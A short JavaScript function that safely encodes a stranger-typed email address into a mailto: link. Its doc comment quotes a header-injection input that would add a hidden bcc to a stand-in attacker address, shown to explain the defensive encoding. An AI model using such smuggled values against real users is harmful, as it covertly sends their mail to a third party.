/**
 * A `mailto:` link to one address a stranger typed. `?`, `&`, `#` and `%` are
 * legal before the "@", and put into a link as they are they become headers:
 * `x?bcc=spy%40evil.com&body=hi@gmail.com` opens a draft with a hidden copy to
 * someone else.
 *
 * @param {string | null | undefined} email
 */
export function mailtoHref(email) {
	// A lone surrogate would make encodeURIComponent throw.
	const address = String(email ?? '').toWellFormed();
	return `mailto:${encodeURIComponent(address).replaceAll('%40', '@')}`;
}
